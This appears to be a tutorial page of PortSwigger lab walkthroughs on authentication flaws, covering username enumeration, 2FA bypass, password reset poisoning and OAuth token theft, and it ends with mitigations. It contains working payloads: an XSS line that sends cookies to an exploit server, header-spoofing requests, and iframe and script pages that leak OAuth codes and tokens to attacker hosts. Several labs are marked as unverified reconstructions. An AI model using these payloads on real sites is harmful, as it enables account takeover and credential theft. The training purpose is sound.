[Home](../README.md) / [All topics](README.md) / Access and login

# Authentication vulnerabilities

> **In plain words:** Weak spots in passwords, two-factor codes, password resets and social login.

A login page asks one simple question: "Is it really you?" Let's see how many ways a website can get the answer wrong. Grab a coffee, this is a big one, and it's one of the most fun.

**On this page:** [So, what is it?](#so-what-is-it) · [Common causes](#common-causes) · [Example: registering a name that looks the same](#example-registering-a-name-that-looks-the-same) · [Impact: why should you care?](#impact-why-should-you-care) · [Types of authentication](#types-of-authentication) · [Labs: password login](#labs-password-login) · [Labs: two-factor codes](#labs-two-factor-codes) · [Labs: other login features](#labs-other-login-features) · [Labs: OAuth](#labs-oauth) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (19)</b></summary>

1. [Usernames revealed by different replies](#lab-usernames-revealed-by-different-replies)
2. [Usernames revealed by small differences](#lab-usernames-revealed-by-small-differences)
3. [Usernames revealed by response time](#lab-usernames-revealed-by-response-time)
4. [IP block that resets](#lab-ip-block-that-resets)
5. [Usernames revealed by account lock](#lab-usernames-revealed-by-account-lock)
6. [Several passwords in one request](#lab-several-passwords-in-one-request)
7. [Simple 2FA bypass](#lab-simple-2fa-bypass)
8. [Broken 2FA logic](#lab-broken-2fa-logic)
9. [Brute-force the 2FA code](#lab-brute-force-the-2fa-code)
10. ["Stay logged in" cookie](#lab-stay-logged-in-cookie)
11. [Offline password cracking](#lab-offline-password-cracking)
12. [Password reset with broken logic](#lab-password-reset-with-broken-logic)
13. [Password reset poisoning via middleware](#lab-password-reset-poisoning-via-middleware)
14. [Guess a password through "change password"](#lab-guess-a-password-through-change-password)
15. [Authentication bypass via the implicit flow](#lab-authentication-bypass-via-the-implicit-flow)
16. [Forced profile linking](#lab-forced-profile-linking)
17. [Account hijacking via redirect_uri](#lab-account-hijacking-via-redirect_uri)
18. [Stealing tokens through an open redirect](#lab-stealing-tokens-through-an-open-redirect)
19. [Stealing tokens through a proxy page](#lab-stealing-tokens-through-a-proxy-page)

</details>

## So, what is it?

Weak login and session handling lets attackers steal passwords, keys or session tokens and act as other users. It was previously called "Broken Authentication".

## Common causes

- Weak password rules
- Insecure password storage
- Poor session management
- No multi-factor authentication
- Credentials placed in URLs
- Weak password recovery

## Example: registering a name that looks the same

1. A user called `darren` already exists, and the site refuses a second `darren`.
2. The attacker registers `   darren`, with three spaces in front, and chooses a password.
3. The site accepts it as a new user.
4. When the attacker logs in with that name, the site removes the spaces and opens the real `darren` account.

**Fix:** clean up the name in the same way at registration and at login, before checking whether it exists.

## Impact: why should you care?

Picture a stranger inside your email account. That's the feeling we're talking about:

- An attacker gets into someone's account and everything in it.
- If that account belongs to an admin, the whole site may be lost.
- One reused password can open accounts on other sites too.
- Even a weak account can reveal internal pages with more to attack.

## Types of authentication

| Factor | Example |
|---|---|
| Something you know | A password or security answer |
| Something you have | A phone or security token |
| Something you are or do | A fingerprint or behaviour pattern |

Problems usually come from:

- **Weak protection** against brute-force attacks.
- **Logic flaws** that let an attacker skip the check, known as broken authentication.

## Labs: password login

Pick one lab and stay with it until it clicks. Nobody finishes this page in one evening.

### Lab: Usernames revealed by different replies

**Your goal:** Find a valid username and its password.

**The method:** The site says one thing for an unknown user and another for a wrong password.

**Let's do it, step by step**

1. Send a failed login to Intruder and mark the username.
2. Load the username list and start the attack.
3. Sort by length. One reply differs: "Incorrect password". That username exists.
4. Put it in the request, mark the password and load the password list.
5. The `302` reply shows the right password. Log in.

### Lab: Usernames revealed by small differences

**Your goal:** Find a valid username when the messages look the same.

**The method:** A tiny typing difference, such as a missing full stop, gives it away.

**Let's do it, step by step**

1. Send a failed login to Intruder and mark the username.
2. In **Settings > Grep - Extract**, select the text `Invalid username or password.`
3. Start the attack and sort by the extracted column.
4. One message has a space instead of the full stop. That is the valid username.
5. Repeat with the password list and look for the `302`.

### Lab: Usernames revealed by response time

**Your goal:** Find a valid username by listening to the clock.

**The method:** The site checks the password only if the user exists. A very long password makes that check noticeably slower.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Send a login to Repeater. After several failures your IP address is blocked.
2. Add `X-Forwarded-For: 1`. A new number each time avoids the block.
3. Use a password of about 100 characters. Your own username takes longer than an unknown one.
4. In Intruder, choose a **Pitchfork** attack. Mark the header number and the username.
5. Use numbers 1 to 100 for the header and the username list for the name.
6. Show the **Response received** column. The slowest reply is the valid user. Repeat to be sure.
7. Run it again for the password and look for the `302`.

Reference: [walkthrough by dollarboysushil](https://infosecwriteups.com/authentication-vulnerabilities-lab-5-username-enumeration-via-response-timing-16b07552275a).

### Lab: IP block that resets

**Your goal:** Guess the password for `carlos` without being blocked.

**The method:** The failure counter goes back to zero when you log in correctly.

**Let's do it, step by step**

1. Notice that you are blocked after 3 wrong logins, but a correct one resets the count.
2. Make a username list that alternates `wiener`, `carlos`, `wiener`, `carlos`.
3. Make a password list that alternates your own password with one guess.
4. In Intruder, use **Pitchfork** and set the resource pool to 1 request at a time.
5. Start it. The `302` for `carlos` shows the password.

### Lab: Usernames revealed by account lock

**Your goal:** Find a valid username and password.

**The method:** Only real accounts can be locked, so the lock message is the clue.

**Let's do it, step by step**

1. In Intruder, choose **Cluster bomb**. Mark the username and add an empty position after the password.
2. Use the username list, and null payloads set to 5, so each name is tried 5 times.
3. The longer reply, "too many incorrect login attempts", shows a real user.
4. Now test the password list for that user, with **Grep - Extract** on the error message.
5. One reply has no error. Wait a minute for the lock to end, then log in with it.

### Lab: Several passwords in one request

**Your goal:** Avoid the login limit.

**The method:** The login uses JSON and accepts a list of passwords, so 100 guesses count as one.

**Let's do it, step by step**

1. Send the login request to Repeater. The body is JSON.
2. Replace the password with a list of all candidates:

```json
{
  "username": "carlos",
  "password": ["password1", "password2", "password3"]
}
```

3. Send it. A `302` means one was right.
4. Right-click, choose **Show response in browser** and open the page as `carlos`.

### Good to know: HTTP Basic authentication

The browser sends the username and password with every request, only encoded, not encrypted:

```http
Authorization: Basic base64(username:password)
```

## Labs: two-factor codes

### Lab: Simple 2FA bypass

**Your goal:** Log in as `carlos` without the code.

**The method:** The site logs you in after the password and only *asks* for the code afterwards.

**Let's do it, step by step**

1. Log in to your own account and note the address of the account page.
2. Log out. Log in as `carlos` with his password.
3. When you are asked for the code, change the URL to `/my-account`.
4. You're in. The code was never checked.

### Lab: Broken 2FA logic

**Your goal:** Log in as `carlos` knowing only his username.

**The method:** A `verify` value decides whose code is checked, and you can change it.

**Let's do it, step by step**

1. Log in as yourself and look at `GET /login2` and `POST /login2`.
2. Log out. Send `GET /login2` with `verify=carlos`. This creates a code for him.
3. Send `POST /login2` to Intruder with `verify=carlos` and mark the code.
4. Try every number from 0000 to 9999.
5. Open the `302` response in your browser.

### Lab: Brute-force the 2FA code

**Your goal:** Guess the code although two wrong tries log you out.

**The method:** A Burp macro logs in again before each guess.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Log in as `carlos` and see that you are logged out after 2 wrong codes.
2. In **Settings > Sessions**, add a session handling rule that covers all URLs.
3. Add the action **Run a macro** and record `GET /login`, `POST /login` and `GET /login2`.
4. Test the macro. The last reply should ask for the code.
5. Send `POST /login2` to Intruder, mark `mfa-code` and use numbers 0000 to 9999.
6. Set the resource pool to 1 request at a time and start.
7. Open the `302` response in your browser. If none appears, run it again, because the code changes.

## Labs: other login features

### Lab: "Stay logged in" cookie

**Your goal:** Open the account of `carlos` by building his cookie.

**The method:** The cookie is only the username and an MD5 hash of the password, so it can be recreated:

```text
base64(username + ':' + md5(password))
```

**Let's do it, step by step**

1. Log in with **Stay logged in** and decode the cookie to see this format.
2. Log out. Send `GET /my-account` with the cookie to Intruder.
3. Mark the cookie and load the password list.
4. Add payload rules in this order: hash with MD5, add the prefix `carlos:`, encode with Base64.
5. Start it. The reply that contains **Update email** used the right cookie.

### Lab: Offline password cracking

**Your goal:** Steal the cookie, then recover the password at home.

**The method:** Stored XSS sends you the cookie, and its MD5 hash can be looked up.

**Let's do it, step by step**

1. Post this comment:

```html
<script>document.location='//YOUR-EXPLOIT-SERVER.exploit-server.net/'+document.cookie</script>
```

2. Open the exploit server's log and copy the victim's `stay-logged-in` cookie.
3. Decode it from Base64. It shows `carlos:` and a hash.
4. Crack the hash with a wordlist.
5. Log in as `carlos` and delete the account.

### Lab: Password reset with broken logic

**Your goal:** Set a new password for `carlos`.

**The method:** The link contains a token, but the server never checks it when you submit the form.

**Let's do it, step by step**

1. Request a reset for your own account and open the link in the email.
2. Set a new password and send that request to Repeater.
3. Delete the token value in both the URL and the body. It still works, so it isn't checked.
4. Change the username to `carlos` and send it.
5. Log in as `carlos` with the new password.

### Lab: Password reset poisoning via middleware

**Your goal:** Make the site send the victim's reset token to you.

**The method:** The site builds the link in the email from a header you control.

**Let's do it, step by step**

1. Send `POST /forgot-password` to Repeater.
2. Add this header and change the username to `carlos`:

```http
X-Forwarded-Host: YOUR-EXPLOIT-SERVER.exploit-server.net
```

3. Send it. `carlos` clicks the link, and the token appears in your exploit server's log.
4. Open your own valid reset link and replace the token with his.
5. Set a new password and log in as `carlos`.

### Lab: Guess a password through "change password"

**Your goal:** Find the password for `carlos`.

**The method:** With two different new passwords, the error message tells you whether the current one was right, and the account is never locked.

**Let's do it, step by step**

1. Log in and send a password change to Intruder.
2. Change the username to `carlos` and enter two **different** new passwords.
3. Mark the current password and load the list.
4. Add a **Grep - Match** rule for `New passwords do not match`.
5. The reply with that text used the correct password. Log in with it.

## Labs: OAuth

OAuth is the "Log in with..." button. It lets a site ask another service for limited access to your account. The `scope` value says what it wants.

| Step | Authorization code flow | Implicit flow |
|---|---|---|
| 1 | Authorization request | Authorization request |
| 2 | You log in and agree | You log in and agree |
| 3 | A code is returned | An access token is returned |
| 4 | The site swaps the code for a token | API call |
| 5 | The token is returned | Your data is returned |
| 6 | API call | |
| 7 | Your data is returned | |

**First, look around.** These addresses on the authorization server often describe its features:

```text
/.well-known/oauth-authorization-server
/.well-known/openid-configuration
```

### Lab: Authentication bypass via the implicit flow

**Your goal:** Log in as `carlos`.

**The method:** The site trusts the email address sent with the token and never checks that they belong together.

**Let's do it, step by step**

1. Log in with the social account and watch the requests in Burp.
2. Find `POST /authenticate`. It contains an email address, username and token.
3. Send it to Repeater and change the email address to `carlos@carlos-montoya.net`.
4. Send it, choose **Request in browser** and open the link. You are `carlos`.

### Lab: Forced profile linking

**Your goal:** Reach the admin panel.

**The method:** The linking request has no `state` value, so it works for whoever opens it. That is CSRF.

**Let's do it, step by step**

1. Log in and choose to attach a social profile, with intercept on.
2. Forward requests until you see `GET /oauth-linking?code=...`. Copy the URL and **drop** the request, so the code stays unused.
3. On the exploit server, put it in an iframe and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/oauth-linking?code=STOLEN-CODE"></iframe>
```

4. Log out, then log in with your social profile. It is now linked to the admin's account.
5. Open the admin panel and delete `carlos`.

### Lab: Account hijacking via redirect_uri

**Your goal:** Steal the admin's login code.

**The method:** The OAuth server sends the code to any address in `redirect_uri`.

**Let's do it, step by step**

1. Log in, log out and log in again. Find `GET /auth?client_id=...`.
2. In Repeater, change `redirect_uri` to your exploit server. The code appears in your log, so it isn't checked.
3. Put that URL in an iframe on the exploit server and deliver it:

```html
<iframe src="https://oauth-YOUR-OAUTH-SERVER.oauth-server.net/auth?client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```

4. Copy the victim's code from the log.
5. Open `/oauth-callback?code=STOLEN-CODE` on the site. You are the admin.

If the address *is* checked, try to confuse the check:

```text
https://default-host.com &@foo.evil-user.net#@bar.evil-user.net/
https://oauth-authorization-server.com/?client_id=123&redirect_uri=client-app.com/callback&redirect_uri=evil-user.net
localhost.evil-user.net
```

### Lab: Stealing tokens through an open redirect

**Your goal:** Get the admin's API key.

**The method:** `redirect_uri` must stay on the site, but `/../` lets you move to a page that redirects elsewhere.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Find the open redirect. **Next post** uses `/post/next?path=...` and accepts any address.
2. Combine both in `redirect_uri`:

```text
https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit
```

3. The token arrives after `#`, which servers can't see. Host this script to send it to your log:

```html
<script>
if (!document.location.hash) {
  window.location = 'https://oauth-YOUR-OAUTH-SERVER.oauth-server.net/auth?client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit/&response_type=token&nonce=399721827&scope=openid%20profile%20email';
} else {
  window.location = '/?' + document.location.hash.substr(1);
}
</script>
```

4. Deliver it and copy the token from the log.
5. Send `GET /me` to the OAuth server with `Authorization: Bearer` and the stolen token.
6. Submit the API key from the reply.

### Lab: Stealing tokens through a proxy page

**Your goal:** Get the admin's API key when there is no open redirect.

**The method:** The comment form sends its own address to its parent page with `postMessage`, and it doesn't care who the parent is.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Open `/post/comment/comment-form` and read its script. It posts `window.location.href` to any parent.
2. Use `/../` in `redirect_uri` to end up on that form.
3. Host this page and deliver it:

```html
<iframe src="https://oauth-YOUR-OAUTH-SERVER.oauth-server.net/auth?client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email"></iframe>
<script>
window.addEventListener('message', function(e) {
  fetch("/" + encodeURIComponent(e.data.data));
}, false);
</script>
```

4. The token appears in your log. Use it with `GET /me`, as in the previous lab.

## Mitigation: how do we fix it?

You've seen how logins fall over. Let's build one that doesn't:

- **Use MFA.** Prefer an authenticator app over SMS.
- **Limit login attempts,** for example a short lockout after 5 failures.
- **Use long passwords.** Allow at least 12 characters and spaces, without forced symbol rules.
- **Protect sessions** with short lifetimes and secure cookie flags.
- **Watch for stolen passwords** by checking services such as Have I Been Pwned.
- **Hash and salt passwords** with bcrypt or Argon2.
- **Disable old login methods,** such as HTTP Basic and FTP logins.
- **Validate and normalize input.**

---

### Before you go

That was the biggest page of them all. Take a break, you earned it! After that, let's forge some wristbands.

Previous: [Broken access control](03-broken-access-control.md) | Next: [JWT attacks](05-jwt.md)
